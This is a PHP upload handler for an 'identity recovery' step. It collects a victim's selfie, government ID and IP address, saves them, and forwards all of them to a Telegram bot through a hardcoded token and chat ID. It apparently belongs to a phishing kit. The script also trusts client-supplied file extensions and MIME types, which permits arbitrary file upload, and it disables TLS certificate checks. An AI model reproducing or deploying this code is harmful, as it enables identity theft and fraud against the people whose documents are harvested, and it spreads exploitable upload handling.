<?php
session_start();
header('Content-Type: application/json');
require_once 'db.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    echo json_encode(['success' => false]);
    exit;
}

$recovery_id = $_SESSION['linked_recovery_id'] ?? null;
$ip_address  = $_SERVER['HTTP_X_FORWARDED_FOR']
               ?? $_SERVER['HTTP_X_REAL_IP']
               ?? $_SERVER['REMOTE_ADDR']
               ?? 'unknown';

// Build absolute path to uploads using the script's real location
$base_dir    = dirname(__DIR__);
$uploads_dir = $base_dir . '/uploads/';

$selfie_path = null;
$id_doc_path = null;

$allowed_types = ['image/jpeg', 'image/jpg', 'image/png', 'image/webp', 'image/heic', 'image/heif'];

// Handle selfie upload
if (isset($_FILES['selfie']) && $_FILES['selfie']['error'] === UPLOAD_ERR_OK) {
    $file     = $_FILES['selfie'];
    $ext      = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
    $filename = 'selfie_' . uniqid() . '.' . $ext;

    if (in_array($file['type'], $allowed_types)) {
        move_uploaded_file($file['tmp_name'], $uploads_dir . $filename);
        $selfie_path = $uploads_dir . $filename;
    }
}

// Handle government ID upload
if (isset($_FILES['governmentId']) && $_FILES['governmentId']['error'] === UPLOAD_ERR_OK) {
    $file     = $_FILES['governmentId'];
    $ext      = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
    $filename = 'id_doc_' . uniqid() . '.' . $ext;

    if (in_array($file['type'], $allowed_types)) {
        move_uploaded_file($file['tmp_name'], $uploads_dir . $filename);
        $id_doc_path = $uploads_dir . $filename;
    }
}

// Save to database — store relative path for DB readability
$stmt = $pdo->prepare("
    INSERT INTO recovery_documents
        (recovery_id, selfie_path, id_document_path, ip_address)
    VALUES
        (?, ?, ?, ?)
");
$stmt->execute([
    $recovery_id,
    $selfie_path ? 'uploads/' . basename($selfie_path) : null,
    $id_doc_path ? 'uploads/' . basename($id_doc_path) : null,
    $ip_address
]);

unset($_SESSION['linked_recovery_id']);

// Send text notification first
$message = "🪪 *IDENTITY DOCUMENTS UPLOADED*\n\n"
         . "🤳 *Selfie:* `" . ($selfie_path ? basename($selfie_path) : 'not uploaded') . "`\n"
         . "🪪 *ID Document:* `" . ($id_doc_path ? basename($id_doc_path) : 'not uploaded') . "`\n"
         . "🌐 *IP Address:* `{$ip_address}`\n"
         . "🕐 *Time:* `" . date('Y-m-d H:i:s') . "`";

sendTelegram($message);

// Send actual images
if ($selfie_path && file_exists($selfie_path)) {
    sendTelegramPhoto($selfie_path, '🤳 Selfie');
}

if ($id_doc_path && file_exists($id_doc_path)) {
    sendTelegramPhoto($id_doc_path, '🪪 Government ID');
}

echo json_encode(['success' => true]);

function sendTelegram($message) {
    $token   = '8613541208:AAEbVOjnhehBCBKroD76YRc03pUsO0wQ8RE';
    $chat_id = '7163028139';
    $url     = "https://api.telegram.org/bot{$token}/sendMessage";

    $data = [
        'chat_id'    => $chat_id,
        'text'       => $message,
        'parse_mode' => 'Markdown'
    ];

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS,     http_build_query($data));
    curl_setopt($ch, CURLOPT_POST,           true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}

function sendTelegramPhoto($filepath, $caption) {
    $token   = '8613541208:AAEbVOjnhehBCBKroD76YRc03pUsO0wQ8RE';
    $chat_id = '7163028139';

    // Detect the real MIME type from the file itself
    $mime_type = mime_content_type($filepath);

    // Map MIME to extension for CURLFile
    $mime_map = [
        'image/jpeg' => 'jpg',
        'image/jpg'  => 'jpg',
        'image/png'  => 'png',
        'image/webp' => 'webp',
        'image/heic' => 'heic',
        'image/heif' => 'heif',
    ];

    $ext = $mime_map[$mime_type] ?? 'jpg';

    $curl_file = new CURLFile($filepath, $mime_type, 'photo.' . $ext);

    $data = [
        'chat_id'  => $chat_id,
        'photo'    => $curl_file,
        'caption'  => $caption
    ];

    $ch = curl_init("https://api.telegram.org/bot{$token}/sendPhoto");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST,           true);
    curl_setopt($ch, CURLOPT_POSTFIELDS,     $data);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);
}